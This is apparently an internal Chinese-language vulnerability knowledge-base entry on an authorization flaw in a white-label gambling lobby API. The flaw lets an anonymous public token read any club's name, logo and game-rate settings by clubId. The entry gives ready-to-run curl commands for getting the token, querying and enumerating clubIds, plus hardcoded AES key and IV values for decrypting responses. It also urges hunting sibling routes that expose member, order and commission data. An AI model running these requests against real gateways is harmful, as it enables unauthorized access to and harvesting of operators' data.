# WG-lobby 白标盘 /hall/api/club/manager/logo/settings —— 按 clubId 无归属校验读任意俱乐部展示配置

## 定性

`club/manager` 是俱乐部**管理面**命名空间，但 `logo/settings` 在服务端不做调用方归属校验，
只把 query 里的 `clubId` 当对象键直接取对象。调用方只需要一个**匿名公开**的 staticToken
（`getSysInfo` 下发，非用户凭据），不需要账号、登录、Cookie、设备态。

与 kb 674 的区别（别混）：

| 条目 | 参数 | 数据面 | 结论 |
|---|---|---|---|
| kb 674 `club/manager/{gameRate,applyInfo,isApplyOpen}` | `siteCode` 头 | 站点级单例配置，`clubId` 不影响返回 | 跨租户未授权读 |
| **本条** `club/manager/logo/settings`、`gameRate?clubId=` | `clubId` query | 单个俱乐部对象（logo/名称/游戏费率） | 无归属校验的按 ID 越权读，clubId 可枚举 |

同族网关行为不完全一致，同一个 clubId 在这条链路上是**真实对象键**（不存在的值回 41150）。

## 前置条件

- `/hall/api` 网关可达（源站 `IP:port`，或解析到同 IP 的落地域名）。
- 请求头带 `siteCode: <租户号>` 与 `currency: <该租户启用币种>`（USDT / CNY / PHP / VND …）。
- `token` 用匿名 `getSysInfo` 下发的公开 staticToken（每次可重取，不是用户会话）。
- 本机有代理时必须 `curl --noproxy '*'` / `requests(trust_env=False)`，否则代理页造出假 200。
- 只读探测，≤2 req/s；**严禁**调用同命名空间的 `apply` / `setting` / `uploadFile` 等写侧。

## 复现

### 0) 取公开 staticToken

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: <TENANT>' -H 'currency: USDT' \
  'https://<GATEWAY>/hall/api/gohal/getSysInfo?os_type=4'
```

```json
HTTP 200 / 8811B
{"code":1,"data":{"token":"<uuid4 公开 staticToken>", ...}}
```

### 1) 一发定性：读他方俱乐部展示配置

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: <TENANT>' -H 'currency: USDT' \
  -H 'token: <STATIC_TOKEN>' -H 'x-version: 9' \
  'https://<GATEWAY>/hall/api/club/manager/logo/settings?clubId=<ID>'
```

```json
HTTP 200 / 492B（k1 信封，解密后）
{"code":1,"data":{
  "clubId": 101,
  "clubName": "A测试俱乐部",
  "clubLogo": "{$WG_BUCKET_SITE$}/siteadmin/skin/lobby_asset/common/common/club/club_img_jlbgl_logo_bear1.png",
  "clubLogoIndex": "0",
  "logoType": 0
}}
```

返回体含 `clubName` / `clubLogo` / `clubNameStyle` / `logoType` 等展示配置 ——
这些是**别人俱乐部**的配置，而调用方没有任何归属身份。

### 2) 阴性对照：证明 clubId 是对象键而不是被忽略

```bash
for CID in 1 2 <TENANT_CODE>; do
  curl -sk --noproxy '*' --http1.1 \
    -H 'siteCode: <TENANT>' -H 'currency: USDT' \
    -H 'token: <STATIC_TOKEN>' -H 'x-version: 9' \
    "https://<GATEWAY>/hall/api/club/manager/logo/settings?clubId=$CID"; echo
done
```

```json
HTTP 200 / 68B  {"errorCode":41150,"code":0,"msg":"参数异常"}
```

- 存在 → `code=1` + 该 clubId 的数据；不存在 → `41150 参数异常`。
  **这个二值差就是「按值取对象」的证明，也是排除误报必须做的一步。**
- 若任意 clubId 都回同一份 `code=1` 数据 → 参数被忽略，属站点级配置，不是本条。

### 3) 同族复核：gameRate 也接受 clubId

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: <TENANT>' -H 'currency: USDT' \
  -H 'token: <STATIC_TOKEN>' -H 'x-version: 9' \
  'https://<GATEWAY>/hall/api/club/manager/gameRate?clubId=<ID>'
```

```json
HTTP 200 / 341B（明文）
{"code":1,"data":{"gameSetting":[{"clubPlatformId":1,"gameRate":20,"isOpen":true},...],"marginMode":0}}
```

同一 clubId 在两条路由上指向同一俱乐部 → 对象键语义一致。

### 4) 枚举（只读）

`clubId` 从 1 到 N 串行（≤2 req/s），按 41150 / code=1 二分记录存在性，导出
`clubId → clubName / clubLogo / gameRate[]` 台账。这条链路的 clubId 空间可枚举。

### 5) 响应为密文时

部分集群对响应做 k1 信封（AES-128-CBC + PKCS7）：

- 一套：`k1 = md5(staticToken + md5hex(staticToken))[2:18]`（见 kb `wg-lobby-sitecode1150-...`）；
- 另一套：固定 key `46233ef7d5e864a0` / IV `5421698523412578`（见 kb 674）。

均为前端 bundle 内公开常量，不是用户凭据。pycryptodome 解密后再看 `code`。

## 判据清单

| 现象 | 结论 |
|---|---|
| 200 + 解密后 `code=1`，`data.clubId` 与请求值一致 | 按 clubId 越权读成立 |
| 同一 clubId 换不带 token 的请求 → 401/空 | 证明 staticToken 是唯一门槛（公开值） |
| 存在 clubId `code=1` / 不存在回 `41150 参数异常` | clubId 是真实对象键，可枚举 |
| 任意 clubId 回同一份数据 | 参数被忽略，**不是**本条（见 kb 674 那种站点级配置） |
| 200 但 body 是 HTML/代理页 | 代理污染，加 `--noproxy '*'` |

## 影响与边界

- 未授权读取任意存在俱乐部的展示/游戏配置，配合 41150 可枚举 clubId 空间。
- **边界必须写清**：该路由只回俱乐部展示与游戏配置，**不含**成员姓名、手机号、银行卡、佣金明细，
  不构成资金或个人数据泄露，也不能据此拿到后台权限。
- 严重度 low：它的价值在「命名空间归属校验缺失 + clubId 是对象键」这一判据 ——
  一旦同族出现按 `clubId` 取成员/订单/佣金明细的路由，就是直接的数据读取入口，应优先枚举该命名空间。

## 失败常见原因

- 缺 `siteCode` / `currency` 头或路径不带 query → 空 body / 536B 密文 / 币种关闭错误码。
- `token` 失效 → 重新 `getSysInfo` 取（staticToken 与用户会话无关，随时可取）。
- 缺 `x-version: 9` → 部分集群拒绝。
- 该租户是 Cash Mode / 未启用俱乐部功能 → `code=0`，换租户或换网关。
- 走了系统代理 → 假 200 / HTML，务必 `--noproxy '*'`。
- 网关 Host 不属于该池（别的白标盘）→ 404 / HTML。

## 参考产物

- `/opt/artex/data/tasks/5/i53845/{s2.py,s3.py,s5.py,s2.json,s3.json,s5.json}`